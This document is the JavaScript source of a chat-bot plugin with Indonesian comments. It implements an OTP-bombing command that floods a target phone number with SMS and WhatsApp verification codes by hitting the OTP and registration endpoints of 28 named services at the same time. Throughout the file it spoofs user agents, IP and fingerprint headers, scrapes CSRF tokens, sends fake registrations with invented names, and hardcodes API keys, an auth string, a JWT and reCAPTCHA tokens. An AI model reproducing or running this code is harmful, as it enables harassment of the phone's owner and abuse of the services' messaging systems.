// cr: haimiya md kureza
// plugin: otpspam-direct — banjiri nomor target dengan OTP langsung ke endpoint masing-masing layanan
// command: .spamotpdirect <nomor>  → semua layanan sekaligus, hasilnya breakdown
//          .spamotpenc2    <nomor>  → sama, tapi nomor disamarkan di output (enc mode)
// source endpoints: astra daihatsu, carro, swiggy, bodyshop, tokopedia, top-indo, flip,
//                   skul.id, starlite, eraspace, pinhome, misteraladin, yogya, tiptip,
//                   duniagames, rumah123, mitsubishi, internet rakyat, sahabat daihatsu,
//                   uangme, greensm, bonus belanja, 99.co

import crypto from 'crypto'

// ─── HELPERS ──────────────────────────────────────────────────────────────────

function ua() {
  const agents = [
    'Mozilla/5.0 (Linux; Android 13; Pixel 7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36',
    'Mozilla/5.0 (Linux; Android 12; Samsung Galaxy S21) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Mobile Safari/537.36',
    'Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1',
  ]
  return agents[Math.floor(Math.random() * agents.length)]
}

function uuid() {
  return crypto.randomUUID()
}

function normalize_phone(raw) {
  const s = raw.trim().replace(/\D/g, '')
  if (s.startsWith('62')) return s.slice(2)
  if (s.startsWith('0'))  return s.slice(1)
  return s
}

function intl_phone(p) {
  return '+62' + (p.startsWith('0') ? p.slice(1) : p)
}

function getSetCookies(res) {
  const raw = res.headers.get('set-cookie') || ''
  return raw ? raw.split(/,(?=[^ ])/) : []
}

async function fetch_timeout(url, opts = {}, ms = 10000) {
  const ctrl = new AbortController()
  const timer = setTimeout(() => ctrl.abort(), ms)
  try {
    const r = await fetch(url, { ...opts, signal: ctrl.signal })
    return r
  } finally {
    clearTimeout(timer)
  }
}

function maskNumber(num) {
  const s = String(num)
  if (s.length < 7) return s
  return s.slice(0, 4) + '****' + s.slice(-3)
}

// ─── LAYANAN ──────────────────────────────────────────────────────────────────

async function spam_astra_daihatsu(phone) {
  try {
    const p = normalize_phone(phone)
    const r = await fetch_timeout('https://data-web.tam-icm.com/api/public/vendors/register', {
      method: 'POST',
      headers: { 'Accept': 'application/json, text/plain, */*', 'Content-Type': 'application/json', 'Origin': 'https://www.toyota.astra.co.id', 'Referer': 'https://www.toyota.astra.co.id/', 'User-Agent': ua() },
      body: JSON.stringify({ phoneNumber: p })
    }, 10000)
    return r.status >= 200 && r.status < 300
  } catch { return false }
}

async function spam_carro_co(phone) {
  try {
    const p = normalize_phone(phone)
    const msisdn = p.startsWith('0') ? '+62' + p.slice(1) : '+62' + p
    const r = await fetch_timeout('https://carro.co/_actions/requestOtp', {
      method: 'POST',
      headers: { 'Accept': 'application/json', 'Content-Type': 'application/json', 'Origin': 'https://carro.co', 'Referer': 'https://carro.co/id', 'User-Agent': ua() },
      body: JSON.stringify({ countryCode: 'id', locale: 'id', mobileNumber: msisdn, provider: 'whatsapp', recaptchaAction: 'id_idid_requestotp', recaptchaResponse: '03AFcWeA41o202JUPXmK9YzzE_8W96M' })
    }, 10000)
    return r.status >= 200 && r.status < 300
  } catch { return false }
}

async function spam_carro_sso(phone) {
  try {
    const p = normalize_phone(phone)
    const phone_no = p.startsWith('0') ? p.slice(1) : p
    const r = await fetch_timeout('https://api.sso.carro.co/api/login/mobile', {
      method: 'POST',
      headers: { 'Accept': 'application/json', 'Content-Type': 'application/json', 'Origin': 'https://sso.carro.co', 'Referer': 'https://sso.carro.co/', 'User-Agent': ua() },
      body: JSON.stringify({ phone_code: '62', phone_no, send_via: 'whatsapp' })
    }, 10000)
    return r.status >= 200 && r.status < 300
  } catch { return false }
}

async function spam_swiggy(phone) {
  try {
    const p = normalize_phone(phone)
    const mobile = p.startsWith('0') ? p.slice(1) : p
    const r = await fetch_timeout('https://www.swiggy.com/mapi/auth/signup', {
      method: 'POST',
      headers: { 'Accept': '*/*', 'Content-Type': 'application/json', 'Origin': 'https://www.swiggy.com', 'Referer': 'https://www.swiggy.com/auth/register', 'User-Agent': ua() },
      body: JSON.stringify({ name: 'wtf', email: '', password: '', referral_code: '', mobile, countryCode: '62' })
    }, 10000)
    return r.status >= 200 && r.status < 300
  } catch { return false }
}

async function _bodyshop(phone, otpType) {
  try {
    const p = normalize_phone(phone)
    const identifier = p.startsWith('0') ? '62' + p.slice(1) : (p.startsWith('62') ? p : '62' + p)
    const r = await fetch_timeout('https://ms-api.thebodyshop.co.id/users/v1/otp/request', {
      method: 'POST',
      headers: { 'Accept': 'application/json', 'Content-Type': 'application/json', 'Origin': 'https://www.thebodyshop.co.id', 'Referer': 'https://www.thebodyshop.co.id/', 'User-Agent': ua() },
      body: JSON.stringify({ identifier, otpType })
    }, 10000)
    return r.status >= 200 && r.status < 300
  } catch { return false }
}

async function spam_tokopedia(phone) {
  try {
    const p = normalize_phone(phone)
    const phone_number = p.startsWith('0') ? p : '0' + p
    const query = 'mutation OTPRequestV2($input: OTPRequestInput!) { OTPRequest(input: $input) { success message errorMessage } }'
    const r = await fetch_timeout('https://gql.tokopedia.com/graphql/OTPRequest', {
      method: 'POST',
      headers: { 'Accept': '*/*', 'Content-Type': 'application/json', 'Origin': 'https://www.tokopedia.com', 'Referer': 'https://www.tokopedia.com/register/', 'User-Agent': ua() },
      body: JSON.stringify({ query, variables: { input: { phoneNumber: phone_number, via: 'WA' } } })
    }, 10000)
    return r.status >= 200 && r.status < 300
  } catch { return false }
}

async function spam_topindoku(phone) {
  try {
    const p = normalize_phone(phone)
    const phone_str = p.startsWith('0') ? p : '0' + p
    const r = await fetch_timeout('https://www.top-indo.com/api/register/otp-request', {
      method: 'POST',
      headers: { 'Accept': '*/*', 'Content-Type': 'application/json', 'Origin': 'https://www.top-indo.com', 'Referer': 'https://www.top-indo.com/register', 'User-Agent': ua() },
      body: JSON.stringify({ uuid: uuid(), phone: phone_str, via: 'WA', hash: 'gruenbf12d2' })
    }, 10000)
    return r.status >= 200 && r.status < 300
  } catch { return false }
}

async function _flip(phone, channel) {
  try {
    const p = normalize_phone(phone)
    const msisdn = p.startsWith('0') ? '+62' + p.slice(1) : '+62' + p
    const r = await fetch_timeout('https://customer.flip.id/web/user-auth/api/v3.1/otp', {
      method: 'POST',
      headers: { 'Accept': '*/*', 'Content-Type': 'application/json', 'Origin': 'https://flip.id', 'Referer': 'https://flip.id/', 'User-Agent': ua() },
      body: JSON.stringify({ channel, credential: msisdn, device_identifier: uuid(), phone_number: msisdn, type: 12 })
    }, 10000)
    return r.status >= 200 && r.status < 300
  } catch { return false }
}

async function spam_skulid_sms(phone) {
  try {
    const p = normalize_phone(phone)
    const msisdn = p.startsWith('0') ? '62' + p.slice(1) : '62' + p
    const body = new URLSearchParams({ phone: msisdn, type: 'register', channel: 'sms', stakeholder: '' }).toString()
    const r = await fetch_timeout('https://api2.skul.id/v2/otp/request', {
      method: 'POST',
      headers: { 'Accept': 'application/json', 'Authorization': 'Bearer undefined', 'Origin': 'https://my.skul.id', 'Referer': 'https://my.skul.id/', 'User-Agent': ua(), 'Content-Type': 'application/x-www-form-urlencoded' },
      body
    }, 10000)
    return r.status >= 200 && r.status < 300
  } catch { return false }
}

async function spam_starlite(phone) {
  try {
    const p = normalize_phone(phone)
    const r = await fetch_timeout('https://starliteindonesia.com/api/customer-registration/phone-otp/request', {
      method: 'POST',
      headers: { 'Accept': 'application/json', 'Content-Type': 'application/json', 'Origin': 'https://starliteindonesia.com', 'Referer': 'https://starliteindonesia.com/?register=active', 'User-Agent': ua(), 'X-Api-Key': '280999IFTTH' },
      body: JSON.stringify({ phone_number: p })
    }, 10000)
    return r.status >= 200 && r.status < 300
  } catch { return false }
}

async function spam_eraspace(phone) {
  try {
    const p = normalize_phone(phone)
    const msisdn = p.startsWith('0') ? '62' + p.slice(1) : '62' + p
    const device_id = uuid()
    const epoch = String(Math.floor(Date.now() / 1000))
    const signature = crypto.createHash('sha256').update(`${device_id}|eraspace|${epoch}`).digest('hex')
    const r = await fetch_timeout('https://jeanne.eraspace.com/customers/v3/otp/request', {
      method: 'POST',
      headers: { 'Accept': 'application/json', 'Authorization': 'Basic Y3VzdGJhc2ljOk9MV2llWlVvQlA=', 'Content-Type': 'application/json', 'Device-id': device_id, 'Epoch': epoch, 'Origin': 'https://eraspace.com', 'Referer': 'https://eraspace.com/', 'Signature': signature, 'User-Agent': ua() },
      body: JSON.stringify({ identifier: msisdn, regionCode: 'ID', type: 'identifier_validation' })
    }, 10000)
    return r.status >= 200 && r.status < 300
  } catch { return false }
}

async function spam_pinhome(phone) {
  try {
    const p = normalize_phone(phone)
    const phone_number = p.startsWith('0') ? p.slice(1) : p
    const g = await fetch_timeout('https://www.pinhome.id/daftar', { headers: { 'User-Agent': ua() } }, 10000)
    const cookies = getSetCookies(g)
    let csrf = 'v4.local.t_ptNAXqCfG4kJzbUe7Ek1jCW8VC'
    for (const c of cookies) { const m = c.match(/^X7kCsrf=([^;]+)/); if (m) { csrf = m[1]; break } }
    const r = await fetch_timeout('https://www.pinhome.id/api/odyssey/proxy/pinaccount/auth/verification/request-otp', {
      method: 'POST',
      headers: { 'Accept': '*/*', 'Content-Type': 'text/plain;charset=UTF-8', 'Origin': 'https://www.pinhome.id', 'Referer': 'https://www.pinhome.id/daftar', 'User-Agent': ua(), 'X-Csrf-Token': csrf, 'Cookie': 'X7kCsrf=' + csrf },
      body: JSON.stringify({ applicationType: 'Pinhome Web', countryCode: '62', otpType: 'register', accountType: 'customers', phoneNumber: phone_number })
    }, 10000)
    return r.status >= 200 && r.status < 300
  } catch { return false }
}

async function spam_misteraladin(phone) {
  try {
    const p = normalize_phone(phone)
    const phone_number = p.startsWith('0') ? p.slice(1) : p
    const g = await fetch_timeout('https://m.misteraladin.com/register', { headers: { 'User-Agent': ua() } }, 10000)
    const cookies = getSetCookies(g)
    let xsrf = '7f48cbc3ecccddd3675c018595ab122749844a38618dc8259dd9a72223f05449'
    for (const c of cookies) { const m = c.match(/^XSRF-TOKEN=([^;]+)/); if (m) { xsrf = m[1]; break } }
    const name = ['Andi', 'Budi', 'Cici', 'Dewi', 'Eko'][Math.floor(Math.random() * 5)] + ' ' + ['Santoso', 'Wijaya', 'Pratama'][Math.floor(Math.random() * 3)]
    const r = await fetch_timeout('https://m.misteraladin.com/web-api/members/auth/otp-request', {
      method: 'POST',
      headers: { 'Accept': 'application/json', 'Content-Type': 'application/json', 'Origin': 'https://m.misteraladin.com', 'Referer': 'https://m.misteraladin.com/register', 'User-Agent': ua(), 'X-Xsrf-Token': xsrf, 'Cookie': 'XSRF-TOKEN=' + xsrf },
      body: JSON.stringify({ phone_number, phone_number_country_code: 62, fullname: name, pages: null, type: 'register' })
    }, 10000)
    return r.status >= 200 && r.status < 300
  } catch { return false }
}

async function spam_yogyagroup(phone) {
  try {
    const p = normalize_phone(phone)
    const base = 'https://yokitchen-new.yogyagroup.com'
    const g = await fetch_timeout(base + '/register', { headers: { 'User-Agent': ua() } }, 10000)
    const text = await g.text()
    const m = text.match(/<input[^>]*name="_token"[^>]*value="([^"]+)"/)
    const token = m ? m[1] : 'zBVC42Choz42VKyTtt90V9mpfliuYKJZNd4bNwat'
    const name = ['Andi', 'Budi'][Math.floor(Math.random() * 2)] + ' ' + ['Santoso', 'Wijaya'][Math.floor(Math.random() * 2)]
    const boundary = '----XYZ' + Math.random().toString(36).slice(2)
    const parts = [
      `--${boundary}`, 'Content-Disposition: form-data; name="token"', '', token,
      `--${boundary}`, 'Content-Disposition: form-data; name="full_name"', '', name,
      `--${boundary}`, 'Content-Disposition: form-data; name="phone_number"', '', p,
      `--${boundary}`, 'Content-Disposition: form-data; name="birthday"', '', '2000-01-01',
      `--${boundary}`, 'Content-Disposition: form-data; name="tnc"', '', 'on',
      `--${boundary}--`
    ]
    const body = parts.join('\r\n')
    const r = await fetch_timeout(base + '/register/request-otp', {
      method: 'POST',
      headers: { 'Accept': 'application/json', 'Origin': base, 'Referer': base + '/register', 'User-Agent': ua(), 'Content-Type': `multipart/form-data; boundary=${boundary}` },
      body
    }, 10000)
    return r.status >= 200 && r.status < 300
  } catch { return false }
}

async function spam_tiptip(phone) {
  try {
    const p = normalize_phone(phone)
    const phone_plus = p.startsWith('0') ? '+62' + p.slice(1) : '+62' + p
    const ip = ['27.124.95.190', '103.150.45.1', '114.10.120.56'][Math.floor(Math.random() * 3)]
    const hex = n => Array.from({ length: n }, () => '0123456789abcdef'[Math.floor(Math.random() * 16)]).join('')
    const fp = [hex(14), hex(14), hex(6), hex(5), hex(14)].join('-')
    const r = await fetch_timeout('https://api.tiptip.id/authentication/guest/v1/phone/otp/send', {
      method: 'POST',
      headers: { 'Accept': 'application/json', 'Channel': 'WEB', 'Channel-App-Version': '2.27.30', 'Channel-Fingerprint': fp, 'Channel-Fingerprint-Additional': 'b3c922e09ddfd89237bf35d47070bed1', 'Content-Type': 'application/json', 'Country-Code': 'ID', 'Ip-Address': ip, 'Language': 'id', 'Origin': 'https://tiptip.id', 'Referer': 'https://tiptip.id/sign-up?ref=%2F', 'Request-Id': hex(8), 'User-Agent': ua() },
      body: JSON.stringify({ action: 'SIGN_UP', delivery_method: 'WA', phone_number: phone_plus })
    }, 15000)
    return r.status >= 200 && r.status < 300
  } catch { return false }
}

async function spam_duniagames(phone) {
  try {
    const p = normalize_phone(phone)
    const r = await fetch_timeout('https://api.duniagames.co.id/api/user/api/v2/user/send-otp', {
      method: 'POST',
      headers: { 'Accept': 'application/json', 'Content-Type': 'application/json', 'User-Agent': ua(), 'Referer': 'https://duniagames.co.id/', 'Origin': 'https://duniagames.co.id' },
      body: JSON.stringify({ phoneNumber: intl_phone(p), userName: p })
    }, 10000)
    return r.status >= 200 && r.status < 300
  } catch { return false }
}

async function spam_rumah123(phone) {
  try {
    const p = normalize_phone(phone)
    const msisdn = p.startsWith('0') ? '62' + p.slice(1) : p
    const ip = ['27.124.95.226', '27.124.95.227'][Math.floor(Math.random() * 2)]
    const r = await fetch_timeout('https://www.rumah123.com/api/otp/request-otp', {
      method: 'POST',
      headers: { 'Accept': 'application/json', 'Content-Type': 'application/json;charset=utf-8', 'User-Agent': ua(), 'Origin': 'https://www.rumah123.com', 'Referer': 'https://www.rumah123.com/user/login' },
      body: JSON.stringify({ ipAddress: ip, phoneNumber: msisdn, portalId: 1, type: 'WHATSAPP', url: 'https://www.rumah123.com/user/login' })
    }, 10000)
    return r.status >= 200 && r.status < 300
  } catch { return false }
}

async function _mitsubishi(phone, method) {
  try {
    const p = normalize_phone(phone)
    const g = await fetch_timeout('https://mymitsubishiapps.com/register', { headers: { 'User-Agent': ua() } }, 10000)
    const text = await g.text()
    const m = text.match(/<meta name="csrf-token" content="([^"]+)"/)
    const token = m ? m[1] : 'dpcXhamymrLsqUnek2hWzHbE2u8B0J4rsl3lE008'
    const body = new URLSearchParams({ _token: token, type: method, value: p, accept_privacy_policy: '1', newsletter: '1' }).toString()
    const r = await fetch_timeout('https://mymitsubishiapps.com/v2/register', {
      method: 'POST',
      headers: { 'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8', 'Accept': 'application/json', 'X-CSRF-TOKEN': token, 'User-Agent': ua(), 'Origin': 'https://mymitsubishiapps.com', 'Referer': 'https://mymitsubishiapps.com/register' },
      body
    }, 10000)
    return r.status >= 200 && r.status < 300
  } catch { return false }
}

async function spam_ira(phone) {
  try {
    const p = normalize_phone(phone)
    const r = await fetch_timeout('https://internetrakyat.id/api/app/auth/send-otp-register', {
      method: 'POST',
      headers: { 'Accept': 'application/json', 'Content-Type': 'application/json', 'x-api-key': '280999!FTTH', 'User-Agent': ua(), 'Origin': 'https://internetrakyat.id', 'Referer': 'https://internetrakyat.id/' },
      body: JSON.stringify({ phone_number: p, recaptcha_token: '0cAFcWeA41o202JUPXmK9YzzE_8W96M_0NTxZro8xo' })
    }, 10000)
    return r.status >= 200 && r.status < 300
  } catch { return false }
}

async function spam_sahabat_daihatsu(phone) {
  try {
    const p = normalize_phone(phone)
    const msisdn = p.startsWith('0') ? '62' + p.slice(1) : p
    await fetch_timeout('https://www.astra-daihatsu.id/register', { headers: { 'User-Agent': ua() } }, 10000)
    const r = await fetch_timeout('https://www.astra-daihatsu.id/otp/whatsapp/generate', {
      method: 'POST',
      headers: { 'Accept': 'application/json', 'Content-Type': 'application/json', 'Origin': 'https://www.astra-daihatsu.id', 'Referer': 'https://www.astra-daihatsu.id/register', 'User-Agent': ua() },
      body: JSON.stringify({ phoneNo: msisdn })
    }, 10000)
    return r.status >= 200 && r.status < 300
  } catch { return false }
}

async function _uangme(phone, send_type) {
  try {
    const p = normalize_phone(phone)
    const account = p.startsWith('0') ? p.slice(1) : p
    const qs = new URLSearchParams({ send_type, phone: account, scene_type: 'login' }).toString()
    const r = await fetch_timeout('https://h5.uangme.id/api/v2/sms_code?' + qs, {
      headers: { 'Accept': 'application/json', 'App_version': '999999', 'Lan': 'id-ID', 'User-Agent': ua(), 'Cookie': '_gcl_au=1.1.1647819770.1785554645' }
    }, 10000)
    return r.status >= 200 && r.status < 300
  } catch { return false }
}

async function spam_greensm(phone) {
  try {
    const p = normalize_phone(phone)
    const msisdn = p.startsWith('0') ? '+62' + p.slice(1) : '+62' + p
    const name = ['Andi', 'Budi', 'Cici'][Math.floor(Math.random() * 3)] + ' ' + ['Santoso', 'Wijaya'][Math.floor(Math.random() * 2)]
    const payload = { HiringSource: 'Direkomendasikan oleh pengemudi lain', Education: 'Pendidikan', City: 'JB', Country: 'ID', Name: name, Tel: msisdn, ReferralCode: '', Source: '', Type: 'EXTERNAL', WorkExperience: 'Sopir kontrak', Campaign: '', AffiliateNumber: '' }
    const r = await fetch_timeout('https://gapi.indo.greensm.com/car/acquisition/create-registration', {
      method: 'POST',
      headers: { 'Accept': 'application/json', 'Content-Type': 'application/json', 'Origin': 'https://driver-registration.indo.greensm.com', 'Referer': 'https://driver-registration.indo.greensm.com/', 'User-Agent': ua() },
      body: JSON.stringify(payload)
    }, 10000)
    return r.status >= 200 && r.status < 300
  } catch { return false }
}

async function spam_bonusbelanja(phone) {
  try {
    const p = normalize_phone(phone)
    const msisdn = p.startsWith('0') ? '62' + p.slice(1) : p
    const name = ['Andi', 'Budi', 'Adrianzz'][Math.floor(Math.random() * 3)] + ' ' + ['Santoso', 'Ganteng'][Math.floor(Math.random() * 2)]
    const r = await fetch_timeout('https://www.bonusbelanja.com/api/auth/registration/app', {
      method: 'POST',
      headers: { 'Accept': '*/*', 'Accept-Language': 'id-ID', 'Content-Type': 'application/json', 'Origin': 'https://www.bonusbelanja.com', 'Referer': 'https://www.bonusbelanja.com/register', 'User-Agent': ua() },
      body: JSON.stringify({ phone: msisdn, name, agreeTnc: true, agreeContact: true })
    }, 10000)
    return r.status >= 200 && r.status < 300
  } catch { return false }
}

async function spam_99co(phone) {
  try {
    const p = normalize_phone(phone)
    const msisdn = p.startsWith('0') ? '+62' + p.slice(1) : '+62' + p
    const jwt = 'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpZCI6ImZmNWExYzY3LWIxYzMtNGRlNi1hNzIyLWNiNjE4MzgwYjVlMiJ9.7jP0_h7mJkYQn5k42K1T6_g9Zg4302-m4_8N4T8O_m4'
    const r = await fetch_timeout('https://www.99us.cc/api/v1/messaging/otp/send-otp-v2', {
      method: 'POST',
      headers: { 'Accept': 'application/json', 'Authorization': 'Bearer ' + jwt, 'Content-Type': 'application/json', 'Origin': 'https://www.99us.cc', 'Referer': 'https://www.99us.cc/register/otp-verification', 'User-Agent': ua() },
      body: JSON.stringify({ brand: '9910', destination_address: msisdn, type_id: 2 })
    }, 10000)
    return r.status >= 200 && r.status < 300
  } catch { return false }
}

// ─── DISPATCHER ───────────────────────────────────────────────────────────────

/**
 * @typedef {{ name: string, fn: (phone: string) => Promise<boolean> }} Service
 * @type {Service[]}
 */
const SERVICES = [
  { name: 'Astra Daihatsu',   fn: spam_astra_daihatsu },
  { name: 'Carro.co',         fn: spam_carro_co },
  { name: 'Carro SSO',        fn: spam_carro_sso },
  { name: 'Swiggy',           fn: spam_swiggy },
  { name: 'BodyShop WA',      fn: p => _bodyshop(p, 'WA') },
  { name: 'BodyShop SMS',     fn: p => _bodyshop(p, 'SMS') },
  { name: 'Tokopedia',        fn: spam_tokopedia },
  { name: 'Top-Indo',         fn: spam_topindoku },
  { name: 'Flip SMS',         fn: p => _flip(p, 'via-sms-by-service') },
  { name: 'Flip WA',          fn: p => _flip(p, 'via-wa-by-service') },
  { name: 'Skul.id SMS',      fn: spam_skulid_sms },
  { name: 'Starlite',         fn: spam_starlite },
  { name: 'Eraspace',         fn: spam_eraspace },
  { name: 'Pinhome',          fn: spam_pinhome },
  { name: 'MisterAladin',     fn: spam_misteraladin },
  { name: 'Yogya Group',      fn: spam_yogyagroup },
  { name: 'TipTip',           fn: spam_tiptip },
  { name: 'DuniaGames',       fn: spam_duniagames },
  { name: 'Rumah123',         fn: spam_rumah123 },
  { name: 'Mitsubishi SMS',   fn: p => _mitsubishi(p, 'phone') },
  { name: 'Mitsubishi WA',    fn: p => _mitsubishi(p, 'whatsapp') },
  { name: 'Internet Rakyat',  fn: spam_ira },
  { name: 'Sahabat Daihatsu', fn: spam_sahabat_daihatsu },
  { name: 'UangMe SMS',       fn: p => _uangme(p, 'sms') },
  { name: 'UangMe WA',        fn: p => _uangme(p, 'whatsapp') },
  { name: 'GreensMart',       fn: spam_greensm },
  { name: 'BonusBelanja',     fn: spam_bonusbelanja },
  { name: '99.co',            fn: spam_99co },
]

/**
 * Fire semua layanan sekaligus (Promise.allSettled), kembalikan breakdown.
 * Tidak ada delay antar layanan — masing-masing punya timeout sendiri.
 *
 * @param {string} phone - raw phone string dari user (08xxx / +62xxx)
 * @returns {Promise<{ ok: boolean, berhasil: number, gagal: number, total: number, breakdown: Record<string, boolean> }>}
 */
async function runAll(phone) {
  const results = await Promise.allSettled(SERVICES.map(s => s.fn(phone)))

  const breakdown = {}
  let berhasil = 0
  let gagal    = 0

  results.forEach((r, i) => {
    const name = SERVICES[i].name
    const ok   = r.status === 'fulfilled' && r.value === true
    breakdown[name] = ok
    ok ? berhasil++ : gagal++
  })

  return { ok: berhasil > 0, berhasil, gagal, total: SERVICES.length, breakdown }
}

// ─── HANDLER ──────────────────────────────────────────────────────────────────

let handler = async (m, { text, prefix, command, reply }) => {
  const p   = prefix || '.'
  const cmd = command || 'spamotpdirect'
  const enc = cmd === 'spamotpenc2'

  if (!text) {
    return reply(
      `❌ *Format Salah!*\n\n` +
      `Contoh:\n` +
      `> ${p}spamotpdirect 08xxxxxxxxxx\n` +
      `> ${p}spamotpenc2 08xxxxxxxxxx _(nomor disamarkan di output)_\n\n` +
      `📌 OTP dikirim langsung ke *${SERVICES.length} layanan* secara bersamaan.\n` +
      `Layanan: Tokopedia, Flip, Carro, Mitsubishi, Pinhome, Starlite, dll.`
    )
  }

  const rawNum = text.trim().split(/\s+/)[0]
  if (!rawNum) return reply('❌ Nomor target wajib diisi.')

  // normalize untuk validasi — normalisasi ulang per-layanan di dalam fn masing-masing
  const stripped = rawNum.replace(/\D/g, '')
  if (stripped.length < 8 || stripped.length > 15) {
    return reply('❌ Format nomor tidak valid. Gunakan format 08xxx atau +62xxx.')
  }

  const display = enc ? maskNumber(rawNum) : rawNum

  reply(
    `⏳ *Mengirim OTP ke ${display}...*\n` +
    `${enc ? '🔒 Mode enc: nomor disamarkan di output log.\n' : ''}` +
    `📡 Menembak *${SERVICES.length} layanan* secara bersamaan, harap tunggu...`
  )

  try {
    const result = await runAll(rawNum)

    // breakdown: tampilkan semua, ✅/❌ per layanan, max 28 baris
    const lines = Object.entries(result.breakdown)
      .map(([svc, ok]) => `${ok ? '✅' : '❌'} ${svc}`)
      .join('\n')

    return reply(
      `${result.berhasil === result.total ? '✅' : result.berhasil > 0 ? '⚠️' : '❌'} *OTP Direct Spam Selesai*\n\n` +
      `📱 Target     : ${display}\n` +
      `✅ Berhasil   : ${result.berhasil}/${result.total}\n` +
      `❌ Gagal      : ${result.gagal}/${result.total}\n\n` +
      `📋 *Breakdown:*\n${lines}`
    )
  } catch (e) {
    return reply('❌ *Error:* ' + e.message)
  }
}

handler.command = ['spamotpdirect', 'otpspamdirect', 'spamotpenc2', 'otpspamenc2']
handler.help    = ['spamotpdirect <nomor>', 'spamotpenc2 <nomor>']
handler.tags    = ['tools']

export default handler
